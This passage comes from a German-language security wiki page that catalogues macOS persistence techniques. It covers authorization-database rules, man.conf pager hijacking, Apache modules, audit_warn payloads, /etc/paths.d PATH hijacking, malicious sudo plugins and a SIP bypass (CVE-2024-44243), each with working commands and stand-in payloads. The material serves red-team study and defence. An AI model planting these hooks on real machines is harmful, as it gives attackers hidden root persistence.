<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

Der **`evaluate-mechanisms`** teilt dem Autorisierungs-Framework mit, dass es **einen externen Mechanismus zur Autorisierung aufrufen** muss. Außerdem sorgt **`privileged`** dafür, dass dieser als root ausgeführt wird.

Löse ihn folgendermaßen aus:

```bash
security authorize com.asdf.asdf
```

Und dann sollte die **staff-Gruppe sudo-Zugriff** haben (zur Bestätigung `/etc/sudoers` lesen).

### Man.conf

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [🟠](https://emojipedia.org/large-orange-circle)
  - Dafür musst du jedoch Root sein, und der Benutzer muss man verwenden
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-34"></span>Speicherort

- **`/private/etc/man.conf`**
  - Root erforderlich
  - **`/private/etc/man.conf`**: Immer wenn man verwendet wird

#### <span class="translation-source-anchor" id="description--exploit-3"></span>Beschreibung & Exploit

Die Konfigurationsdatei **`/private/etc/man.conf`** legt fest, welches Programm oder Skript zum Öffnen von man-Dokumentationsdateien verwendet wird. Der Pfad zur ausführbaren Datei könnte daher so geändert werden, dass jedes Mal eine Backdoor ausgeführt wird, wenn der Benutzer mit man Dokumentation liest.<sup>[[31]](#references)</sup>

Zum Beispiel in **`/private/etc/man.conf`** festlegen:

```
MANPAGER /tmp/view
```

Und erstellen Sie anschließend `/tmp/view` wie folgt:

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Bericht**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [🟠](https://emojipedia.org/large-orange-circle)
  - Dafür sind jedoch root-Rechte erforderlich, und Apache muss laufen
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)
  - Httpd hat keine Entitlements

#### <span class="translation-source-anchor" id="location-35"></span>Speicherort

- **`/etc/apache2/httpd.conf`**
  - root-Rechte erforderlich
  - Auslöser: Wenn Apache2 gestartet wird

#### <span class="translation-source-anchor" id="beschreibung--exploit-4"></span><span class="translation-source-anchor" id="description--exploit-4"></span>Beschreibung & Exploit

Sie können in `/etc/apache2/httpd.conf` angeben, dass ein Modul geladen werden soll, indem Sie eine Zeile wie diese hinzufügen:<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

Auf diese Weise wird dein kompiliertes Modul von Apache geladen. Du musst es lediglich entweder **mit einem gültigen Apple-Zertifikat signieren** oder **dem System ein neues vertrauenswürdiges Zertifikat hinzufügen** und es **damit signieren**.

Falls nötig, kannst du dann Folgendes ausführen, um sicherzustellen, dass der Server gestartet wird:

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Codebeispiel für Dylb:

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### BSM-Audit-Framework

Artikel: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [🟠](https://emojipedia.org/large-orange-circle)
  - Dafür sind jedoch Root-Rechte erforderlich, auditd muss laufen und eine Warnung muss ausgelöst werden
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-36"></span>Speicherort

- **`/etc/security/audit_warn`**
  - Root-Rechte erforderlich
  - **Auslöser**: Wenn auditd eine Warnung erkennt

#### <span class="translation-source-anchor" id="beschreibung--exploit-5"></span><span class="translation-source-anchor" id="description--exploit-5"></span>Beschreibung & Ausnutzung

Immer wenn auditd eine Warnung erkennt, wird das Skript **`/etc/security/audit_warn`** **ausgeführt**. Du könntest also deine Payload darin ergänzen.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Du könntest mit `sudo audit -n` eine Warnung erzwingen.

### <span class="translation-source-anchor" id="startup-items"></span>Startobjekte

> [!CAUTION] > **Dies ist veraltet, daher sollte in diesen Verzeichnissen nichts zu finden sein.**

Das **StartupItem** ist ein Verzeichnis, das sich entweder unter `/Library/StartupItems/` oder unter `/System/Library/StartupItems/` befinden sollte. Sobald dieses Verzeichnis angelegt ist, muss es zwei bestimmte Dateien enthalten:

1. Ein **rc-Skript**: Ein Shell-Skript, das beim Start ausgeführt wird.
2. Eine **plist-Datei** mit dem Namen `StartupParameters.plist`, die verschiedene Konfigurationseinstellungen enthält.

Stelle sicher, dass sowohl das rc-Skript als auch die Datei `StartupParameters.plist` korrekt im **StartupItem**-Verzeichnis abgelegt sind, damit der Startvorgang sie erkennt und verwendet.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Ich kann diese Komponente auf meinem macOS nicht finden. Weitere Informationen enthält der ausführliche Bericht.

Ausführlicher Bericht: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

**emond** wurde von Apple eingeführt und ist ein Protokollierungsmechanismus, der unausgereift oder möglicherweise aufgegeben zu sein scheint, aber weiterhin zugänglich ist. Für Mac-Administratoren ist dieser wenig bekannte Dienst zwar nicht besonders nützlich, doch Bedrohungsakteure könnten ihn als unauffällige Persistenzmethode nutzen, die den meisten macOS-Administratoren wahrscheinlich nicht auffallen würde.<sup>[[34]](#references)</sup>

Wer von seiner Existenz weiß, kann eine böswillige Nutzung von **emond** leicht erkennen. Der LaunchDaemon des Systems für diesen Dienst sucht in einem einzigen Verzeichnis nach auszuführenden Skripten. Zur Überprüfung kann der folgende Befehl verwendet werden:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Speicherort

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Root-Rechte erforderlich
  - **Auslöser**: Mit XQuartz

#### <span class="translation-source-anchor" id="beschreibung--exploit-6"></span><span class="translation-source-anchor" id="description--exploit-6"></span>Beschreibung & Exploit

XQuartz ist **nicht mehr in macOS installiert**. Weitere Informationen findest du in der ausführlichen Beschreibung.<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> Die Installation einer kext ist selbst mit Root-Rechten so kompliziert, dass sie ohne einen Exploit nicht als praktikable Technik für einen Sandbox-Ausbruch oder zur Aufrechterhaltung des Zugriffs gilt.

#### <span class="translation-source-anchor" id="location-38"></span>Speicherort

Damit eine KEXT als Autostart-Element installiert werden kann, muss sie **an einem der folgenden Speicherorte installiert sein**:

- `/System/Library/Extensions`
  - KEXT-Dateien, die in das Betriebssystem OS X integriert sind.
- `/Library/Extensions`
  - KEXT-Dateien, die von Drittanbietersoftware installiert wurden.

Die derzeit geladenen kext-Dateien kannst du wie folgt auflisten:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Weitere Informationen zu [**Kernel-Erweiterungen finden Sie in diesem Abschnitt**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Speicherort

- **`/usr/local/bin/amstoold`**
  - Root-Rechte erforderlich

#### <span class="translation-source-anchor" id="beschreibung--exploitation-4"></span><span class="translation-source-anchor" id="description--exploitation-26"></span>Beschreibung & Ausnutzung

Offenbar verwendete `plist` aus `/System/Library/LaunchAgents/com.apple.amstoold.plist` diese Binärdatei und stellte dabei einen XPC-Dienst bereit ... Allerdings existierte die Binärdatei nicht. Man konnte also dort eine eigene Binärdatei platzieren, die beim Aufruf des XPC-Dienstes ausgeführt wurde.<sup>[[35]](#references)</sup>

Ich kann das auf meinem macOS nicht mehr finden.

### ~~xsanctl~~

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Speicherort

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Root-Rechte erforderlich
  - **Auslöser**: Wenn der Dienst ausgeführt wird (selten)

#### <span class="translation-source-anchor" id="beschreibung--exploit-7"></span><span class="translation-source-anchor" id="description--exploit-7"></span>Beschreibung & Ausnutzung

Offenbar wird dieses Skript nur sehr selten ausgeführt, und ich konnte es auf meinem macOS nicht einmal finden. Wenn Sie mehr erfahren möchten, lesen Sie die ausführliche Beschreibung.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Dies funktioniert in modernen macOS-Versionen nicht**

Hier können auch **Befehle platziert werden, die beim Systemstart ausgeführt werden.** Beispiel eines regulären rc.common-Skripts:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### launchd-Boot-Tasks

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [🔴](https://emojipedia.org/large-red-circle) (Root-Rechte erforderlich)
- Root-Rechte sind erforderlich, außerdem entweder ein **SIP-Bypass** oder die Berechtigung **`kTCCServiceSystemPolicySysAdminFiles`**/Full Disk Access, je nach Pfad

#### <span class="translation-source-anchor" id="location-41"></span>Speicherort

`launchd` enthält in seinem Abschnitt **`__TEXT,__config`** eine eingebettete plist, die frühe „Boot-Tasks“ beschreibt. Mehrere davon verweisen auf Skripte/Binärdateien, die standardmäßig **nicht** vorhanden sind und von einem Angreifer erstellt werden können:

- SIP-Bypass-Gruppe: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- TCC/FDA-Gruppe: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` ist nur unter Sequoia+ bereits vorhanden)

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-19"></span><span class="translation-source-anchor" id="description--exploitation-27"></span>Beschreibung und Ausnutzung

Gib die eingebettete Task-Tabelle aus, um zu sehen, welche Dateien `launchd` ausführt und welche Schlüssel unterstützt werden (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Das Erstellen einer der referenzierten Dateien (z. B. `/etc/rc.server`) bewirkt, dass `launchd` sie beim nächsten Neustart (im Userspace) ausführt. Die nützlichsten Einträge werden durch SIP geschützt oder erfordern TCC SysAdminFiles/Full Disk Access. Daher ist dies eine Technik auf Root-Ebene, die durch einen Neustart ausgelöst wird.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Beschreibung: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

Die Boot-Task `rc.trampoline` führt beim Booten ein **Plattform-Binary (von Apple signiert)** aus, das in der NVRAM-Variablen `apple-trusted-trampoline` gespeichert ist, jedoch **nur, wenn das Boot-Argument `rc.trampoline=1` gesetzt und SIP deaktiviert ist** (mit einer Größenbeschränkung von ~390&nbsp;KB und der Anforderung, zu blockieren oder schnell zurückzukehren). Da dies **Root-Rechte + deaktiviertes SIP + eine von Apple signierte Payload** erfordert, ist es für Persistenz in der Praxis im Wesentlichen ungeeignet und wird hier nur der Vollständigkeit halber aufgeführt.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-und-etcpathsd-path-hijack"></span><span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths und /etc/paths.d (PATH-Hijacking)

- Nützlich, um die Sandbox zu umgehen: [🔴](https://emojipedia.org/large-red-circle) (zum Schreiben sind Root-Rechte erforderlich)
- Root-Rechte erforderlich

#### <span class="translation-source-anchor" id="location-42"></span>Speicherort

- **`/etc/paths`** und **`/etc/paths.d/*`** — werden von **`path_helper`** gelesen (aufgerufen aus `/etc/zprofile`), um beim Login den standardmäßigen `PATH` zu erstellen.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-20"></span><span class="translation-source-anchor" id="description--exploitation-28"></span>Beschreibung und Ausnutzung

Beide gehören Root. Wird ein vom Angreifer kontrolliertes Verzeichnis vorangestellt (durch Bearbeiten von `/etc/paths` oder Ablegen einer Datei in `/etc/paths.d/`), erscheint dieses Verzeichnis früh im `PATH` jeder neuen Login-Shell. Dadurch **verdeckt** ein bösartiges Binary, das wie ein gängiger Befehl benannt ist (`ls`, `git`, …), den echten Befehl und wird ausgeführt, wenn das Opfer ihn das nächste Mal aufruft.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>storagekitd-SIP-Umgehung (CVE-2024-44243)

Analyse: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🔴](https://emojipedia.org/large-red-circle) (erfordert Root-Rechte)
- Root-Rechte erforderlich; das Ergebnis **umgeht SIP**. Betroffen sind macOS **15.0–15.1**; behoben in **15.2**

#### <span class="translation-source-anchor" id="speicherort-41"></span><span class="translation-source-anchor" id="location-43"></span>Speicherort

- Ein Dateisystem-Bundle in **`/Library/Filesystems/`** ablegen.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-21"></span><span class="translation-source-anchor" id="description--exploitation-29"></span>Beschreibung und Ausnutzung

`storagekitd` besitzt das Entitlement **`com.apple.rootless.install.heritable`** und startete die Binärdateien von Dateisystem-Bundles so, dass diese die Fähigkeit zur SIP-Umgehung **erbten**. Durch das Platzieren eines bösartigen Dateisystem-Bundles konnte ein Angreifer Code unter Umgehung von SIP ausführen, um **persistente Kernel-Erweiterungen** zu installieren oder in SIP-geschützte `LaunchDaemon`-Verzeichnisse zu schreiben — eine Persistenz, die bestehen bleibt und normale Schutzmechanismen aushebelt.<sup>[[46]](#references)</sup> Apple behob dies in macOS Sequoia 15.2.

### sudo-Plugins (/etc/sudo.conf)

Analyse: [Über das Schreiben von Sudo-Plugins (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🔴](https://emojipedia.org/large-red-circle) (erfordert Root-Rechte, um `/etc/sudo.conf` zu beschreiben)
- Root-Rechte zur Installation erforderlich; das Plugin wird danach bei **jedem Aufruf von `sudo`** ausgeführt (im Setuid-Root-Kontext)

#### <span class="translation-source-anchor" id="speicherort-42"></span><span class="translation-source-anchor" id="location-44"></span>Speicherort

- **`/etc/sudo.conf`** — `Plugin`-Zeilen laden Shared Objects aus **`/usr/libexec/sudo/`** (oder über einen absoluten Pfad). Die Datei ist standardmäßig nicht vorhanden (sudo verwendet eine integrierte Policy); sie anzulegen bietet daher einen sauberen Hook.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-22"></span><span class="translation-source-anchor" id="description--exploitation-30"></span>Beschreibung und Ausnutzung

`sudo` lädt seine Policy-, Approval- und Audit-Plugins aus `/etc/sudo.conf`. Da `sudo` Setuid-Root verwendet, wird ein bösartiges Shared-Object-Plugin **jedes Mal mit Root-Rechten ausgeführt, wenn ein beliebiger Benutzer `sudo` ausführt** — eine dauerhafte Root-Persistenz, die auch jeden sudo-Befehl mitverfolgt.<sup>[[51]](#references)</sup> macOS liefert sudo 1.9.x aus, das die Plugin-API unterstützt.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### CoreMediaIO-DAL-Plug-ins

Ausführliche Beschreibung: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Minimales Beispiel: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Veralteter Mechanismus:** Seit macOS 12.3 als veraltet eingestuft. macOS 14.1 und spätere Versionen deaktivieren veraltete Video-Plug-ins standardmäßig. Ein Benutzer muss die Unterstützung für veraltete Video-Plug-ins in der Wiederherstellungsumgebung wiederherstellen, bevor dieser Weg funktionieren kann; ein beschreibbares Verzeichnis allein reicht nicht aus. [Aktuelle Support-Hinweise von Apple](https://support.apple.com/en-us/108387).
- Zum Schreiben in das Plug-in-Verzeichnis sind Root-Rechte erforderlich. Ob Code ausgeführt wird, hängt von einem kompatiblen Client ab, der DAL-Plug-ins noch lädt; dies wurde unter macOS 26 nicht zur Laufzeit getestet.

#### <span class="translation-source-anchor" id="speicherort-43"></span><span class="translation-source-anchor" id="location-45"></span>Speicherort

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Root-Rechte erforderlich
  - **Auslöser:** Ein kompatibler Kamera-Client ermittelt Geräte **nachdem die Unterstützung für veraltete Video-Plug-ins wiederhergestellt wurde**. Die Library Validation des Clients kann ein Plug-in eines Drittanbieters blockieren.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-23"></span><span class="translation-source-anchor" id="description--exploitation-31"></span>Beschreibung und Ausnutzung

CoreMediaIO-**DAL**-Plug-ins (Device Abstraction Layer) wurden von einigen Kameraanwendungen innerhalb ihres Prozesses geladen. Apples [Präsentation zu Kameraerweiterungen](https://developer.apple.com/videos/play/wwdc2022/10022/) besagt ausdrücklich, dass veraltete DAL-Plug-ins **nicht** mit FaceTime, QuickTime Player oder Photo Booth funktionierten und dass viele andere Clients Library Validation durchsetzen. Moderne [Core Media I/O-Erweiterungen](https://developer.apple.com/documentation/coremediaio) laufen außerhalb des Prozesses und haben ein separates Installations- und Genehmigungsmodell. Aus der historischen Technik des Ladens innerhalb des Prozesses lässt sich kein allgemeiner Camera-TCC-Bypass auf aktuellen macOS-Versionen ableiten.<sup>[[53]](#references)[[54]](#references)</sup>

Schreibgeschützte Beobachtung unter macOS 26: `/Library/CoreMediaIO/Plug-Ins/DAL` existiert und gehört root. Weder die Unterstützung für veraltete Video-Plug-ins noch das Laden durch einen Client wurde überprüft.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Directory-Service-Plug-ins

Ausführliche Beschreibung: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Veralteter, bedingter Mechanismus:** Erfordert Root-Rechte für die Installation sowie ein Plug-in, das tatsächlich konfiguriert ist und geladen wird. Die Plug-in-API von DirectoryService ist veraltet; prüfen Sie die Open-Directory-Konfiguration des Ziel-Macs, bevor Sie dies als Auslöser beim Systemstart betrachten.

#### <span class="translation-source-anchor" id="speicherort-44"></span><span class="translation-source-anchor" id="location-46"></span>Speicherort

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Root-Rechte erforderlich
  - **Auslöser:** `dspluginhelperd` lädt ein geeignetes, konfiguriertes Plug-in, wenn Open Directory es benötigt. [Apples Leitfaden zur Plug-in-Laufzeit](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) besagt, dass Plug-ins, die nicht für das Laden beim Systemstart konfiguriert sind, bei Bedarf geladen werden können, wenn ihr Knoten geöffnet wird.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-24"></span><span class="translation-source-anchor" id="description--exploitation-32"></span>Beschreibung und Ausnutzung

`dspluginhelperd` unterstützt veraltete DirectoryService-Plug-in-Bundles. Ein bösartiges Plug-in kann einen Weg zur privilegierten Codeausführung bieten, sofern das veraltete Plug-in akzeptiert und aktiviert wird; dieser Weg unterscheidet sich von PAM und Authorization Plugins. Die bloße Existenz des Verzeichnisses belegt nicht, dass ein neu geschriebenes Plug-in beim nächsten Systemstart ausgeführt wird. Apples lokale Handbücher zu `dspluginhelperd(8)` und `opendirectoryd(8)` unter macOS 26.5 führen das Hilfsprogramm und diesen veralteten Pfad weiterhin auf.<sup>[[53]](#references)</sup>

Schreibgeschützte Beobachtung unter macOS 26: `/Library/DirectoryServices/PlugIns` und `/usr/libexec/dspluginhelperd` existieren. Bei diesem Test wurde kein Plug-in installiert, konfiguriert oder geladen.

## <span class="translation-source-anchor" id="persistence-techniken-und-tools"></span><span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Persistenztechniken und -tools

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [2025, das Jahr der Infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Jenseits der guten alten LaunchAgents - 1 - Shell-Startdateien](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Jenseits der guten alten LaunchAgents - 18 - X11 und XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Jenseits der guten alten LaunchAgents - 21 - Erneut geöffnete Anwendungen](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Jenseits der guten alten LaunchAgents - 20 - Terminal-Einstellungen](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Jenseits der guten alten LaunchAgents - 13 - Audio-Plug-ins](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Audio-Unit-Plug-ins (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Jenseits der guten alten LaunchAgents - 12 - QuickLook-Plug-ins](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Jenseits der guten alten LaunchAgents - 22 - LoginHook und LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Jenseits der guten alten LaunchAgents - 4 - Cron-Jobs](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Jenseits der guten alten LaunchAgents - 2 - iTerm2-Start](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Jenseits der guten alten LaunchAgents - 7 - xbar-Plug-ins](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Jenseits der guten alten LaunchAgents - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Jenseits der guten alten LaunchAgents - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Jenseits der guten alten LaunchAgents - 3 - Anmeldeobjekte](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Jenseits der guten alten LaunchAgents - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Jenseits der guten alten LaunchAgents - 24 - Ordneraktionen](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Ordneraktionen für Persistenz unter macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Jenseits der guten alten LaunchAgents - 27 - Dock-Verknüpfungen](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Jenseits der guten alten LaunchAgents - 17 - Farbwähler](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Jenseits der guten alten LaunchAgents - 26 - Finder-Sync-Plug-ins](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Analyse der Persistenz von „Mac File Opener“ (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Jenseits der guten alten LaunchAgents - 16 - Bildschirmschoner](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Zugriff sichern: Bildschirmschoner für Persistenz unter macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Jenseits der guten alten LaunchAgents - 11 - Spotlight-Importer](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Jenseits der guten alten LaunchAgents - 9 - Systemeinstellungsfenster](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Jenseits der guten alten LaunchAgents - 19 - Regelmäßig ausgeführte Skripte](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Jenseits der guten alten LaunchAgents - 5 - Pluggable Authentication Modules (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Jenseits der guten alten LaunchAgents - 28 - Authorization Plugins](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Dauerhafter Diebstahl von Zugangsdaten mit Authorization Plugins (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Jenseits der guten alten LaunchAgents - 30 - Die man-Konfigurationsdatei - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Jenseits der guten alten LaunchAgents - 25 - Apache2-Module](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Jenseits der guten alten LaunchAgents - 31 - BSM-Audit-Framework](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Jenseits der guten alten LaunchAgents - 23 - emond, der Event-Monitor-Daemon](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Jenseits der guten alten LaunchAgents - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Jenseits der guten alten LaunchAgents - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Jenseits der guten alten LaunchAgents - 10 - Anwendungsskriptdateien](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Jenseits der guten alten LaunchAgents - 32 - Dock-Tile-Plug-ins](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Jenseits der guten alten LaunchAgents - 33 - Widgets](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Jenseits der guten alten LaunchAgents - 34 - launchd-Boot-Aufgaben](https://theevilbit.github.io/beyond/beyond_0034/)
